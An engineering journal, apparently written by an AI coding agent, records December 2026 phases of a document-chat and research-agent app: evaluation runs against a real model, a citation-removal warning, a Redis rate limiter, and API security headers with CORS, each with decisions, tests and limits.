- **Discriminated union:** `AnySource` is one of three shapes, and `kind` says which. After
  `source.kind === 'web'`, TypeScript knows that `url` exists. A missing `kind` is a passage.
- **Derived state:** `agentMode = wantsAgent && canUseAgent`. The wish is stored, the truth is
  computed. So the page can never send a combination that the server refuses.
- **Per-use consent:** a permission that ends after one use. A checkbox that stays ticked would
  send the words of a later, private question to the web search.
- **Reverse tabnabbing:** a page opened with `target="_blank"` can reach the opener through
  `window.opener` and send it to a fake login. `rel="noopener"` cuts that.
- **Blob download:** `new Blob([text])` plus `URL.createObjectURL()` gives the text an address that
  only this tab knows. A link with the `download` attribute saves it. No request is made.
- **Allow-list parser:** it knows a short list of things, and everything else is text. The opposite
  is a block-list: parse everything, then remove what is dangerous. That one fails open.

**Decisions:**
- **Our own parser, no Markdown library.** Rejected: `react-markdown`. It would be a new dependency
  for a format that we write ourselves, and it must be set up to refuse HTML, links and images.
- **The web permission is for one question.** Rejected: a switch that stays on. The backend already
  says "for this question only", and the page should not be looser than the API.
- **Checkboxes, not a new switch component.** They are native, work with the keyboard and need no
  code. The model picker is a plain `<select>` for the same reason.
- **Steps are always shown, not folded away.** A run has at most a handful, and a `<details>` that
  React opens and closes fights with the user who clicks it.
- **The file name is the date.** Rejected: the question as the name. It is text of the user that
  would need cleaning for every file system.

**Not built:** the numbers of the sources that each step read are in the data but not on the page:
some of them are not cited, so they would point at nothing. A report has no table of contents.

**Commands:**
```
cd frontend
npm run lint
npm test
npm run build
npm run test:e2e   # a real Chrome, a made-up backend
```

**Verified:** `npm run lint` clean. `npm test`: 168 tests in 11 files passed (59 are new).
`npm run build` works. `npm run test:e2e`: 42 passed (2 are new), among them the old pixel check of
the design and a real download whose file is equal to the report of the server. Backend, unchanged:
ruff, ruff format and mypy clean, 190 unit tests in 4 files and 48 integration tests in 2 files.
I looked at three screenshots of the new parts at 1440 px and 390 px.

**Not verified:** a real run. The frontend has only talked to made-up servers, so no real step, note
or report of gpt-6-luna has been on this page yet. That is step 8.1g, and it needs a paid call.

**Interview Q&A:**
1. *How do you show Markdown from an LLM safely?* The model does not write the Markdown, the server
   does, from checked pieces. The browser then uses a parser that only knows headings, lists, bold
   text and citations. It cannot produce a link or an image, so a prompt injection has nothing to
   aim at. React escapes every text on top of that.
2. *Why is a "javascript:" link dangerous, and how do you stop it?* The browser runs it as code of
   our page, with the login of the user. We parse the address with `new URL()` and accept only the
   protocols `http:` and `https:`. A list of bad protocols would miss the next one.
3. *How does the page stay in step with a server that streams steps?* Server-Sent Events: one
   request, many named events. `step` adds to a list, `text` adds to the answer, `done` ends it, and
   `error` ends it with a message. The same list comes back from the history, so a reload shows
   the same thing.

**Gotchas:**
- **`npx prettier --write` again, and again without a config.** It reformatted 29 files. I restored
  the 14 that I had not edited with `git checkout`, ran it with `--no-semi --single-quote
  --print-width 100` on my own files, and put four old lines back by hand: Prettier keeps an object
  on several lines once it was broken. The rule is in the notes of Phase 5.1c: only your own files,
  and always with these options.
- **A new endpoint under `/chat` took the answers of old tests.** A test helper answers by the start
  of the path, so `/chat/agent` got the reply that was meant for the question.
- **Helpers in a component file break the lint rule for fast refresh.** `describeStep()` and
  `getReportFilename()` moved into `steps.ts` and `report.ts`.
- **Behind an open dialog, the page is hidden from screen readers.** A test that looks for the
  conversation by its role must ask for hidden elements.

## 2026-12-19 — Phase 8.1g: The agent with the real model

**Built:** No code. Five real runs of the agent, one per approved case, against gpt-6-luna and Tavily.
Each was checked by hand: tools, citations, facts, time, saved history and recorded cost. The
measured values are in `evals/results/2026-12-19-agent-manual.json`.

**Files:** `evals/results/2026-12-19-agent-manual.json` (new), this entry. Nothing else changed.

**How it was done:**
1. The containers `api`, `worker` and `frontend` were rebuilt one after the other. The old ones were
   from before Phase 8.1 and had no agent in them.
2. One `GET /usage` to Tavily, from inside the container: plan "Researcher", 0 of 1,000 credits used.
3. A new user, `agent-eval-20261219@example.com`, got the three sample PDFs (45 chunks).
4. T1, T2, T4 and T5 were asked through the API by a script that asks once and never again. T3 was
   asked through the real page in Chrome, so the same run also tested the download.
5. After the runs, everything else was read for free: usage rows, logs, the history, and the PDF
   pages that the answers cite.

**Results:**

| Case | What | Tools | Calls | Time | Cost | Verdict |
|---|---|---|---|---|---|---|
| T1 | Document search | search_documents | 2 | 5.6 s | $0.00045674 | partial |
| T2 | Not in the documents | search_documents | 2 | 5.3 s | $0.00044287 | pass with a note |
| T3 | Report and download | search_documents, generate_report | 2 | 7.5 s | $0.00051819 | pass |
| T4 | Summary | summarize_document | 3 | 7.1 s | $0.00076133 | pass |
| T5 | Web search | web_search | 2 | 5.5 s | $0.00025612 | pass |

The five runs cost $0.00243525, and indexing the PDFs $0.00032616: $0.00276141 in all. No row is an
estimate. Tavily: 1 credit, as its own answer says (`credits: 1.0`).

**What each run showed:**
- **T1** answered "within one hour" for the Service Desk, with the right page. The police deadline
  (24 hours, employee handbook, page 9) is missing. The log says `uncited_text_dropped`, 74
  characters: the model wrote more, without a valid citation after it, and the citation check took
  it out. The user sees a shorter answer and is not told. I do not know if the passage of page 9 was
  among the five that the search found: that is not logged, and asking again would cost money.
- **T2** invented no price and did not use the web. But it did not refuse either: it said, with a
  citation, that the manual names the battery and no price. `refused` is false.
- **T3** has three findings, all correct and all on the pages they cite. The dental cost is under
  "Not found in the sources". The file from the download button is byte-equal to the saved message.
  After a reload the page shows the same report, the same steps and the button again.
- **T4** read 6 of 12 parts, and both the step and the answer say so. All statements are on pages 1
  to 5, which are those parts. The summary was a model call of its own, so the run had three.
- **T5** searched the web once and answered 2018, with three https sources. Each link has
  `target="_blank"`, `rel="noopener noreferrer nofollow"` and no referrer.

**For every run:** the history equals the live answer (text, sources, steps, report, refused). The
`cost_usd` of `done` equals the sum of the usage rows of the run. The logs hold no word of a
question. No run came near a limit: at most 3 of 5 calls, 7.5 of 60 seconds, $0.00076 of $0.01,
12,689 of 16,384 bytes.

**Key concepts:**
- **Precision before recall:** the citation check shows only what has a source. T1 is what that
  costs: a true sentence was removed, and the answer became incomplete.
- **Abstention:** not answering is a correct result. T2 shows two forms of it: the fixed refusal, and
  a cited "the document does not say". Only the first one sets `refused`.
- **A manual evaluation is not a benchmark:** one run per case shows that something can work, not
  how often it does. The same question can go differently tomorrow.
- **Recorded cost and billed cost:** we multiply the tokens that the API reports by the list price.
  The bill is a different system. They should agree, but only the dashboard of OpenAI can say so.

**Decisions:**
- **Five hand-picked cases, once each.** Rejected: an agent mode for `run_evals.py`. It would be new
  code, and 20 questions at up to $0.01 each.
- **Nothing was repeated,** also not T1. A second try after the result is known would only be done
  to get a better number.
- **One user for all runs.** Its daily limit of $0.025 was the hard limit of the whole evaluation.

**Limits of this evaluation:**
- One run per case. No run tested a limit: timeout, budget, the fifth call or a full context are
  covered by unit and integration tests only.
- The web pages of T5 were not opened. "2018" is right, but that the pages say so was not checked.
- The traces in Langfuse and the bill of OpenAI were not read.
- The sample documents are small and written for this project.

**Open, for you to decide (nothing was changed):**
1. T1: should the user be told when text without a source was removed? Today only the log says it.
2. T2: is a cited "the documents do not say" good enough, or must it be the fixed refusal?
3. T3 lists the sources [2] and [5] as the same file and page. They are two passages of one page.

**Commands:**
```
docker compose up -d --build api      # then worker, then frontend, one at a time
docker compose exec -T postgres sh -c 'psql -U "$POSTGRES_USER" -d "$POSTGRES_DB"'
# select request_id, operation, cost_usd from usage_logs order by created_at desc limit 20;
```

**Interview Q&A:**
1. *How did you test an LLM agent with almost no money?* Mocks for everything that has a rule:
   limits, budgets, isolation, citations. Then five real runs for what a mock cannot show: does the
   model choose the right tool and follow the prompt. They cost a quarter of a cent.
2. *What did the real runs find that the tests did not?* That the model sometimes writes a true
   sentence without a citation, and the filter then removes it without a word to the user. The
   tests check that such text is removed. Only a real run shows how often that hurts.
3. *How do you know what a run really cost?* Every call writes a usage row before and after it,
   with the ID of the run. The sum of these rows is the cost, and the API returns the same number
   in `done`. Money that is only reserved shows as an estimate; here there was none.

**Gotchas:**
- **The running containers were 14 hours old and had no agent.** `docker compose ps` said
  "healthy". Only a look inside (`ls` of the agent folder, `echo $AGENT_ENABLED`) showed it.
- **`$$` in SQL inside `sh -c '...'` becomes the process ID.** The queries went into a file that
  is piped into `psql`.
- **A secret can be checked without being shown:** `[ -n "$TAVILY_API_KEY" ] && echo set`.
- **The script for the paid run was tried dry first.** Login, checkbox and selectors were run
  against the real page without a question, so the one paid question could not fail on a typo.

## 2026-12-19 — Phase 8.1g: A warning for removed text, and the results in the README

**Built:** The three open points of the real runs are decided. An answer that lost text to the
citation check now says so, live and after a reload. The citation check itself did not change.
The measured results of the agent are in `evals/README.md`. Two of the three web pages of T5 were
read and state the year; the third could not be read.

**Files:**
- Backend: `services/citations.py` (`dropped`), `services/agent/service.py`, `services/chat.py`,
  `services/chat_history.py`, `schemas/chat.py`, `models/chat.py`, new migration
  `migrations/versions/20261219_0600_add_message_text_removed.py`.
- Frontend: `api/types.ts`, `features/chat/chat-context.ts`, `ChatProvider.tsx`, `saved-chat.ts`,
  `ExchangeView.tsx`.
- Tests: `test_citations.py`, `test_agent_service.py`, `test_chat_routes.py`, and in
  `tests/integration/`: `test_chat.py`, `test_chat_agent.py`, `test_chat_history.py`,
  `test_migrations.py`. Frontend: `chat.test.tsx`, `agent.test.tsx`.
- Docs: `evals/README.md`, `evals/results/2026-12-19-agent-manual.json`, this entry.

**How it works:**
1. `CitationFilter.finish()` already removed text at the end that no citation follows, and wrote
   `uncited_text_dropped` to the log. Now it also sets `dropped = True`.
2. The normal chat and the agent copy this into `text_removed` of the `done` event, and into the
   new column `messages.text_removed`.
3. The history returns `text_removed` with each message.
4. The page shows one grey line under such an answer: "Part of this answer named no source and was
   removed. The answer may be incomplete." The removed text itself is never sent or saved.

No warning in three cases: nothing was cited at all (that is the refusal, which says more), text
*before* a citation (it is shown, not removed), and a report (it lists what it left out itself).

**The three decisions:**
1. **T1:** warn the user, keep the check strict. Done as above.
2. **T2:** a cited "the documents do not say this" is a correct answer, if the cited passage
   supports it. No code change.
3. **T3:** two passages of one page stay two sources. No code change.

**The web pages of T5:** read with a plain fetch, which is free and is not a search.
Source 1 says "The GDPR has been applicable from May 2018 onward", source 2 "has applied since
25 May 2018". Source 3 answered HTTP 403. So 2 of 3 are verified, and one is not.

**Key concepts:**
- **Fail loud, not silent:** a safety filter that removes something should say that it did. The
  user can then ask again, or open the source. Before, only the log knew.
- **A flag, not the text:** the page learns *that* something was removed, never *what*. The removed
  text is exactly the text that we do not trust.
- **Additive migration:** a new column that is `NOT NULL` with a default in the database. Old rows
  read as `false`, and old code that does not name the column can still insert. PostgreSQL keeps
  such a default in its catalog, so no row is rewritten and the table is not locked for long.
- **Old data stays honest:** the T1 answer in the database reads `false`. That means "not
  recorded", because it was written before the column. I did not set it by hand.

**Decisions:**
- **A column, not a key inside `steps` or `sources`.** Rejected: `steps` is NULL for the normal
  chat, which loses text in the same way, and `sources` is a list of citations. A flag about the
  message belongs to the message.
- **One fixed sentence in the page.** Rejected: to add the sentence to the answer text on the
  server. It would be saved as if the model had written it, copied with the answer, and be
  English for ever.
- **The README of the evals, not a new one in the root.** There is no `README.md` in the root:
  PLAN.md has it in Phase 11.1. `evals/README.md` is where the other measured results are.
- **No rebuild of the containers.** Free memory was 0.9 GB. The running API is the old code, and
  it works with the new column. The warning appears after the next build.

**Commands:**
```
# backend/
uv run alembic upgrade head          # adds messages.text_removed
uv run pytest tests/test_citations.py tests/test_agent_service.py tests/test_chat_routes.py
uv run pytest -m integration tests/integration/test_chat.py tests/integration/test_chat_agent.py \
  tests/integration/test_chat_history.py tests/integration/test_migrations.py
# frontend/
npm run lint && npm test && npm run build
# to see the warning in the real page (when memory allows), from the root, one at a time:
docker compose up -d --build api
docker compose up -d --build frontend
```

**Interview Q&A:**
1. *Your citation filter removes text. How does the user know?* The `done` event and the saved
   message carry `text_removed`. The page shows one line under the answer. The filter is as strict
   as before: we tell the user about the gap, we do not fill it.
2. *Why not show the removed text greyed out?* Because it has no source. Showing it "with a
   warning" is how unsupported claims get read and believed. Also, the server never sends it, so
   a changed client cannot show it either.
3. *How do you add a `NOT NULL` column to a table that is in use?* With a default in the database.
   Then old rows have a value, old code can insert without naming the column, and new code can
   be deployed after the migration. A test migrates an old database with rows in it, and compares
   every row before and after.

**Gotchas:**
- **A test that compares the whole `done` event** failed when the event got one more key. Fixed
  by adding the key to the expected value, not by loosening the comparison.
- **The older migration test went to "head"** and compared rows. With one more migration, "head"
  has one more column. The test now leaves the newer column out of its comparison.
- **`done.text` had no full stop:** the filter shows text up to the citation, so "Cats sleep [1]."
  with a dropped end becomes "Cats sleep [1]". My first expected value was wrong, not the code.
- **Backup before the migration:** `pg_dump -Fc`, restored into a scratch database and compared
  by counts and a checksum of the messages, then the scratch database was dropped.

## 2026-12-19 — Phase 9.1a: Rate limits

**Built:** Every route of the API now has a limit on how often one client may call it. The
counters are in Redis, in a small limiter of our own. A request over the limit gets a 429 with
`Retry-After`. If Redis does not answer, logins, new accounts, questions and uploads get a 503,
and reading still works. No new package and no migration.

**Dependency change:** PLAN.md and CLAUDE.md name **slowapi**. It is **not used and not installed**.
I read the source of slowapi 0.1.10 before adding it: it imports the synchronous `limits.storage`
and calls `self.limiter.hit(...)` without `await`, inside its `async` wrapper. So every check
would be a blocking network call on the event loop. With a Redis that hangs, the whole API would
stand still, answer streams included. It also cannot read the email of a login (its key function
gets only the request, and is not async), and it cannot refuse some routes and let others pass
when Redis fails. Approved replacement: about 100 lines on the Redis client that the app already
has. CLAUDE.md and PLAN.md still say "slowapi": they are yours to change.

**Files:**
- New: `backend/src/app/core/rate_limit.py` (the limiter), `backend/src/app/api/rate_limits.py`
  (which route has which rule).
- Changed: `api/v1/auth.py`, `api/v1/chat.py`, `api/v1/documents.py`, `core/config.py`, `main.py`,
  `.env.example`, `docker-compose.yml`.
- Tests: new `tests/test_rate_limit.py`, `tests/test_rate_limit_routes.py`,
  `tests/rate_limit_fakes.py`, `tests/integration/test_rate_limit.py`; changed `tests/conftest.py`;
  frontend `src/App.test.tsx`.

**The limits** (settings, written as `times/seconds`):

| Rule | Routes | Limit | Counted for | Redis down |
|---|---|---|---|---|
| `login` | `POST /auth/login` | 5 in 60 s | the address | 503 |
| `login_account` | the same | 10 in 900 s | the account, from all addresses | 503 |
| `register` | `POST /auth/register` | 3 in 3600 s | the address | 503 |
| `chat` | `POST /chat` | 20 in 60 s | the user | 503 |
| `upload` | `POST /documents` | 10 in 3600 s | the user | 503 |
| `general` | every other route, also `POST /auth/refresh` | 120 in 60 s | the user | passes |
| none | `GET /health` | | | |

The budgets did not change: $0.025 per user and day, $0.01 per run of the agent.

**How it works:**
1. Each route names its rule in the decorator: `dependencies=[Depends(CHAT)]`. FastAPI runs these
   before the dependencies in the parameters. So the limit is checked before the user is loaded
   from the database, before the body is checked, and before anything is searched or hashed.
2. The rule decides whose counter it is. For `chat`, `upload` and `general` it is the user ID
   from the access token. Only the signature and the dates of the token are checked for this,
   which needs no database. Without a good token, the address counts. The rule never lets
   anybody in: `get_current_user` still runs afterwards and decides that.
3. `RateLimiter.hit()` sends one Lua script to Redis: `INCR` the counter, and if it has no end
   yet, give it one with `PEXPIRE`. It returns the count and the milliseconds until the end.
4. Count over the limit: `RateLimitedError`, a 429 with `Retry-After` = the milliseconds left,
   rounded up to seconds, at least 1.
5. No answer from Redis within 0.5 seconds, or an error: a rule with `must_work` raises
   `RateLimitUnavailableError` (503). The `general` rule writes a warning and lets the request pass.
6. A login is counted twice. First for the address, in the decorator. Then for the account, in
   the route, with the email that the login looks up (checked, in lowercase). Both happen before
   the password is hashed. An attempt that the address limit stops is not counted for the account.
7. The key of a counter is `rl:<rule>:<32 hex characters>`. The characters are an HMAC-SHA256 of
   the client, with a key made from `JWT_SECRET`. No email, address, user ID or token is in Redis.

**Key concepts:**
- **Fixed window:** the first request starts a window, and all requests in it are counted. It is
  one key and one number per client, which is cheap. **Its known weakness: around the end of a
  window, up to twice the limit gets through in a short time.** Example with 5 per minute: one
  login at second 0, four at second 59, five more at second 60. That is 9 logins in 2 seconds.
  The limits are chosen so that twice the number is still harmless. A sliding window would need a
  second key and a longer script.
- **Atomic:** "read the count, then add one" as two commands is a race: 50 requests at once could
  all read 4 and all pass. Redis runs a Lua script as one step, so nothing can come between `INCR`
  and `PEXPIRE`. A test sends 50 requests at the same moment: exactly 5 pass, and the counter is 50.
- **Non-blocking:** `await` gives the event loop back while Redis works. One thread serves all
  requests, so one blocking call stops everybody. `asyncio.timeout(0.5)` ends the wait.
- **Fail closed and fail open:** what to do when the guard itself is broken. Closed (503) where a
  missing limit costs money or lets somebody guess passwords. Open where it only costs a little
  load, so that people can still read. A new access token is "open" too: without it, reading
  would end for everybody after 15 minutes.
- **HMAC and not a plain hash:** emails are easy to guess. With SHA-256 alone, somebody who sees
  the keys could hash a list of emails and find who tried to log in. HMAC needs our secret too.

**Decisions:**
- **Our own limiter, not slowapi.** See "Dependency change". Also rejected: the `limits` library
  used directly. It is correct, but a new package, its async Redis needs a second Redis client
  (`coredis`), and the 503 rules would still be our code.
- **Count every login attempt, not only the failed ones.** Rejected: count after a wrong password.
  Then the check and the count are two steps again, and many guesses at the same moment all pass
  the check before the first one is counted.
- **Per user where somebody is logged in, per address only for login and registration.** Many
  people can share one address, and one attacker can have many.
- **Every route names its rule, and a test checks it.** Rejected: one limit for the whole router.
  A test that asks every published route is harder to forget than a default that hides a mistake.
- **`times/seconds` in the settings.** Rejected: "5/minute". It needs a parser for words, for no gain.

**Known limits:**
- **The fixed-window burst** above.
- **Somebody who knows an email can lock its login** for up to 15 minutes, with 10 wrong
  passwords. That is the price of counting per account. People who are logged in keep working.
- **Behind a proxy, all users share one address.** In Docker, the API sees the address of the
  Vite proxy. So "5 logins a minute per address" is for everybody together until Phase 10 tells
  the server which proxy to trust. `X-Forwarded-For` is not read: any client can write it.
- **Not tested with the real Redis stopped.** I did not stop your Redis container. The failure
  tests use the real Redis client against a port where nothing listens, and against a server that
  accepts the connection and never answers.
- A request with a wrong body (422) still counts. A refused request (429) counts too, but it
  does not make the window longer.

**Commands:**
```
# backend/
uv run pytest tests/test_rate_limit.py tests/test_rate_limit_routes.py
uv run pytest -m integration tests/integration/test_rate_limit.py     # needs the Docker Redis
# see the counters (the names show no email and no address)
docker compose exec redis redis-cli --scan --pattern "rl:*"
# the sixth login within a minute is refused
curl -i -X POST http://127.0.0.1:8000/api/v1/auth/login -H "Content-Type: application/json" \
  -d '{"email":"nobody@example.com","password":"wrong-password"}'
```

**Measured with the real app and the real Redis** (API started locally on port 8010, six logins
for an account that does not exist): five answers 401 in about 40 ms each, the sixth 429 in 5 ms
with `Retry-After: 58`. In Redis: `rl:login:…` = 6, `rl:login_account:…` = 5.

**Interview Q&A:**
1. *Why did you not use a library for rate limiting?* I read its code first. It called Redis
   without `await` inside async routes, which blocks the event loop of the whole API. My limiter
   is one Lua script and one awaited call with a timeout, and I can explain every line of it.
2. *How do you make "count and check" safe when many requests come at once?* The count happens
   in Redis, in one script: `INCR` and `PEXPIRE` together. Redis runs a script without letting
   another command in between. `INCR` itself returns the new number, so no request reads an old one.
3. *What happens when Redis is down?* It depends on what the route can cost. Login, registration,
   questions and uploads are refused with 503. Reading passes, and a warning is logged. The
   health route has no limit at all, so the monitoring still sees what is wrong.

**Gotchas:**
- **pydantic-settings tried to read "5/60" as JSON,** because the type of the setting is a
  dataclass. `NoDecode` in the annotation tells it to pass the text on as it is.
- **This FastAPI version hides the routes of an included router** (`_IncludedRouter`), so a test
  that walked `app.routes` found nothing. The test now takes the routes from `app.openapi()` and
  sends a real request to each. That is better anyway: it proves that the rule runs, and runs first.
- **The tests had no Redis,** and the limit is on by default. `tests/conftest.py` switches it off,
  and the tests of the limits pass their own limiter.
- **A cleanup that would have touched your Redis:** a test with `SCRIPT FLUSH` clears the scripts
  of the whole server. I removed it. The tests use database 1 and delete only their own keys.
- **The first start of the local API took about 40 seconds** with little free memory. I waited
  for the health route instead of a fixed time.

## 2026-12-19 — Phase 9.1a: Review changes (refresh fails closed, no retry loops)

**Built:** After the review, a new access token is also refused with 503 when Redis does not
answer. Now no route that changes something goes on without its counter, and a test keeps it so.
The page keeps the login during such a refusal, asks only once, and can still log out.
CLAUDE.md and PLAN.md name the async Redis limiter instead of slowapi.

**Accepted in the review:** 10 login attempts per account in 15 minutes, and the fixed-window
burst. Telling the server which proxy to trust stays open for Phase 10.

**Files:**
- Backend: `api/rate_limits.py` (new rule `REFRESH`), `api/v1/auth.py`, `.env.example`,
  `tests/test_rate_limit_routes.py`.
- Frontend: `lib/queryClient.ts`, `features/documents/useDocuments.ts`, and tests in
  `api/client.test.ts`, `App.test.tsx`, `features/documents/documents.test.tsx`.
- Docs: `CLAUDE.md`, `PLAN.md`, this entry.

**How it works:**
1. `REFRESH = RateLimited("general", by="address", must_work=True)`. It uses the counter and the
   limit of `general` (120 in 60 s), so there is no new setting. Only two things differ: the
   address counts, because nobody is logged in at a refresh, and a Redis failure is a 503.
2. The table of the earlier entry changes in one line: `POST /auth/refresh` is 503 when Redis is
   down. Only `GET` routes still pass, and `GET /health` has no limit.
3. In the page, only a 401 from the refresh ends a login. A 503 or a 429 is passed on as an
   error, and the refresh token stays in the tab. This was already so; now tests say it.
4. TanStack Query repeats a failed request twice if the status is 500 or more. Not any more for
   the code `rate_limit_unavailable`: the server works and has said "not now".
5. The document list asks every 2 seconds while a document is processed. After a request that
   failed, it now waits 15 seconds, and returns to 2 seconds when a request works again.
6. Logging out needs no server: it deletes the refresh token in the tab and cancels all running
   requests. So it works whatever the API answers.

**Review of the routes that change something:** there are five, all `POST`: login, registration,
refresh, upload and question. All five are `must_work` now. The second counter of a login (per
account) is `must_work` too. The test of all routes now also checks
`rule.must_work is (method != "get")`, so a new `POST` or `DELETE` route with the `general` rule
fails the test.

**Key concepts:**
- **The price of fail closed here:** an access token lives 15 minutes, and after a reload of the
  page it is gone at once. If Redis is down for longer, nobody gets a new one, so reading stops
  too, although the reading routes themselves would pass. Before this change, reading would have
  gone on. That is the safer side: a route that gives out logins is never without its limit.
- **Transient and final errors:** 401 from a refresh means "this login is over", and the page
  forgets it. 429 and 503 mean "not now", and the page must keep the login. Mixing them up would
  log everybody out during every short outage.
- **Retry storm:** when a server is in trouble, clients that repeat at once make it worse. So the
  page does not repeat a deliberate refusal by itself, and asks for news less often after one.

**Decisions:**
- **One counter for refresh and general, not a new rule with its own number.** Rejected: a
  setting `RATE_LIMIT_REFRESH`. It would be a new limit that nobody has approved, for a route
  that a page calls once in 15 minutes.
- **No automatic retry for `rate_limit_unavailable` only.** Rejected: no retry for every 503.
  Other 503s (the local model is busy, a video check timed out) can pass a moment later, and
  their retry was decided in earlier phases.
- **Slower polling after any failed request, not only after this code.** One rule is easier to
  explain, and a server that answers 500 also gains nothing from a question every 2 seconds.

**Known limits:**
- The page shows the message and a "Try again" button. It does not try again by itself when
  Redis is back, except for the slow polling of the document list.
- A question or an upload that gets a 503 is not repeated. That was already so for all changes.
- All earlier limits stay: the fixed-window burst, the account lock by a stranger, and one
  shared address behind a proxy until Phase 10.

**Commands:**
```
# backend/
uv run pytest tests/test_rate_limit.py tests/test_rate_limit_routes.py tests/test_auth_routes.py
# frontend/
npm run lint && npm test && npm run build
```

**Interview Q&A:**
1. *Your refresh route fails closed. What does that cost?* During a long Redis outage, nobody
   can get a new access token, so after at most 15 minutes even reading stops. I accept that,
   because a route that hands out logins without any limit is the worse failure.
2. *How does the client tell "log in again" from "try again later"?* By the status of the
   refresh. Only 401 ends the session. 429 and 503 keep the refresh token and show the message
   of the server, and the next request simply tries the refresh again.
3. *How do you stop clients from hammering a server that is in trouble?* Changes are never
   repeated automatically. Reads are repeated twice for real server errors, but not for a
   deliberate "not now". And the one place that polls slows down from 2 to 15 seconds after a failure.

**Gotchas:**
- **Prettier re-wrapped one old line** in `client.test.ts` although I gave it the project's
  options. The diff check for removed lines showed it, and I put the line back.
- **A test of a retry would be slow:** with two repeats, the error appears only after about three
  seconds. The new test waits at most one second for it, so it fails if the repeats come back.
- **The earlier entry of today says** that refresh passes when Redis is down, and that CLAUDE.md
  and PLAN.md still name slowapi. Both are out of date since this entry.

## 2026-12-19 — Phase 9.1b: Security headers and CORS

**Built:** Every answer of the API now carries a fixed set of security headers, also errors,
streams and files. Web pages of other origins can call the API from a browser only if their
origin is named in `CORS_ORIGINS`. A `*` stops the app at startup. No new package.

**Files:**
- Changed: `backend/src/app/core/middleware.py` (`SecurityHeadersMiddleware`),
  `backend/src/app/core/config.py` (three settings, `check_origin`), `backend/src/app/main.py`,
  `.env.example`, `docker-compose.yml`.
- New: `backend/tests/test_web_security.py`.
- The frontend did not change.

**The settings** (all three are explained in `.env.example`):

| Setting | Default | Meaning |
|---|---|---|
| `CORS_ORIGINS` | empty | Origins that may call the API from a browser, separated by commas. Empty: none. `*` is refused |
| `HSTS_ENABLED` | `false` | `true` sends `Strict-Transport-Security` for one year. Only for a deployment with HTTPS |
| `API_DOCS_ENABLED` | `true` | `false` removes `/api/v1/docs` and `/api/v1/openapi.json` |

**The headers on every answer:**

| Header | Value | Why |
|---|---|---|
| `Content-Security-Policy` | `default-src 'none'; frame-ancestors 'none'; base-uri 'none'; form-action 'none'` | The API sends data. If a browser ever shows an answer as a page, it may load and run nothing |
| `X-Content-Type-Options` | `nosniff` | The browser takes our type and does not guess one from the bytes |
| `X-Frame-Options` | `DENY` | The same as `frame-ancestors`, for old browsers |
| `Referrer-Policy` | `no-referrer` | A link in an answer does not tell another site where the user came from |
| `Cross-Origin-Resource-Policy` | `same-origin` | Another site cannot load an answer as its own picture or script |
| `Permissions-Policy` | `camera=(), microphone=(), geolocation=()` | Only matters for the docs page |
| `Cache-Control` | `no-store`, if the route set none | Answers hold private data |
| `Strict-Transport-Security` | `max-age=31536000; includeSubDomains`, only if `HSTS_ENABLED` | See below |

**How it works:**
1. `SecurityHeadersMiddleware` is plain ASGI, like the two older ones. It wraps `send`, and when
   the message "the answer starts" passes, it writes the headers into it. A stream is not held
   back: the events after the start pass untouched.
2. It is the **outermost** middleware. So it also sees the answers that the other ones write
   themselves: the 500 after a crash, the 413 for a body that is too large, and the answer to a
   CORS preflight.
3. CORS is Starlette's `CORSMiddleware`, added only if `CORS_ORIGINS` has an entry. It sits
   around the request ID and the body limit, so their errors get the CORS headers too.
4. For a request with an allowed `Origin`, it adds `Access-Control-Allow-Origin` with that origin,
   `Vary: Origin`, and `Access-Control-Expose-Headers: Retry-After, X-Request-ID`.
5. A browser asks first (`OPTIONS`, the preflight) before it sends a login header or JSON. The
   middleware answers that itself: allowed are `GET` and `POST`, and the request headers
   `Authorization`, `Content-Type` and `X-Request-ID`. A preflight reaches no route, so it needs no
   login and is not counted by the rate limit.
6. `allow_credentials` is off. The login is a token that the page puts into a header. The browser
   has no cookie of ours to add.
7. Only the path `/api/v1/docs` gets a weaker policy, and only while the docs are on: scripts and
   styles from `cdn.jsdelivr.net`, and the one script in the page itself. `openapi.json` is data
   and keeps the strict policy. FastAPI's second page, `/docs/oauth2-redirect`, is removed.

**Key concepts:**
- **Same-origin policy and CORS:** a script of one origin (scheme, host and port) may not read
  answers of another one. CORS is how a server makes exceptions. **It is the browser that
  enforces it.** The server still answers a foreign page, but without the allow header, and the
  browser then keeps the answer from the script. `curl` ignores all of this. So CORS protects
  the users of browsers, and it is not access control: that is still the login.
- **Preflight:** for a request that a plain HTML form could not send, the browser first sends
  `OPTIONS` and asks "may this origin use this method and these headers?".
- **Exposed headers:** a script of another origin can read only a few headers of an answer.
  `Retry-After` is not one of them, so it must be named, or the page could not tell the user
  how long to wait.
- **Why `*` is refused:** with it, every website could call the API from a visitor's browser.
  With a login in a header it could not send that login, but it could use the visitor's place
  in a company network, and it is one changed line away from a real hole.
- **HSTS:** tells the browser to use only HTTPS for this host, and to remember that. Browsers
  ignore it on plain HTTP, and on HTTPS it cannot be taken back for a year. So it is a switch.
- **CSP:** a list of what a page may load. `default-src 'none'` allows nothing. The docs page
  needs `'unsafe-inline'` for its start script, which is why it is the only exception.

**Decisions:**
- **Starlette's CORS middleware, not our own.** It is in the stack already and well tested. The
  rate limiter was different: there the library blocked the event loop. Price: a refused
  preflight is a plain text 400 from Starlette, not our error shape. Only a browser reads it.
- **Security headers outermost, then CORS, then the request ID.** Rejected: the request ID
  outermost. Then its own 500 after a crash would have no CORS headers, and a page of another
  origin would see "network error" instead of our message. Price: a preflight has no request ID
  and no line in our log.
- **Origins as one line with commas.** Rejected: a JSON list, which is what pydantic-settings
  reads by default. It is easy to get wrong in a `.env` file and in a dashboard.
- **A switch for the docs, not a second policy for everything.** The weak policy is given to one
  exact path. With the docs off, no path gets it.

**Checked in a real Chrome** (API started locally on port 8010 with one allowed origin, pages
served from two other local ports):
- The docs page showed all 15 operations under its policy. A script from another site was refused.
- From the allowed origin: health 200. A request with a login header was answered 401, and the
  page could read the code. The sixth login got 429, and the page could read `Retry-After: 60`.
- From the other origin: every request was blocked by the browser ("blocked by CORS policy").

**Known limits:**
- **The frontend's own page gets none of these headers.** They are on the API. The page comes
  from the Vite server now, and from a static host later: its headers belong to Phase 10.
- **HSTS and the docs switch are not set for production anywhere yet.** Phase 10 must set
  `HSTS_ENABLED=true`, `API_DOCS_ENABLED=false` and `CORS_ORIGINS` to the address of the frontend.
- **The docs page trusts a CDN**, and allows inline scripts on that one page.
- For a foreign origin, Starlette still sends `Access-Control-Expose-Headers`. Without the allow
  header that permits nothing.
- The real frontend was not opened against the new API: the containers were not rebuilt. Through
  the Vite proxy, everything is one origin, so CORS plays no part there.

**Commands:**
```
# backend/
uv run pytest tests/test_web_security.py
# what a browser gets (after rebuilding the api container)
